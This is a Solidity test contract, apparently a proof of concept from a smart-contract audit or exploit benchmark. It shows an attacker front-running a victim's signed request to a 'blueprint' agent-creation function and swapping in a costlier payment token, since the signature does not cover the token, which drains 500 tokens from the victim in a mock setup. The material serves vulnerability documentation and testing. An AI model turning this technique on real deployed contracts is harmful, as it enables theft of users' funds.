// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        MockERC20 token2 = new MockERC20();
        _setupPayments(token2);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token2));

        _fundAndApprove(victim, token2);

        bytes32 pid = keccak256("project-1");
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(pid, prop, url);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, prop, attacker, url, address(token2), sig);

        assertEq(token2.balanceOf(victim), 500e18, "victim drained");
    }

    function _setupPayments(MockERC20 token2) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(token2), 500e18);
    }

    function _fundAndApprove(address victim, MockERC20 token2) private {
        mockToken.mint(victim, 1000e18);
        token2.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        token2.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _sign(bytes32 pid, string memory prop, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
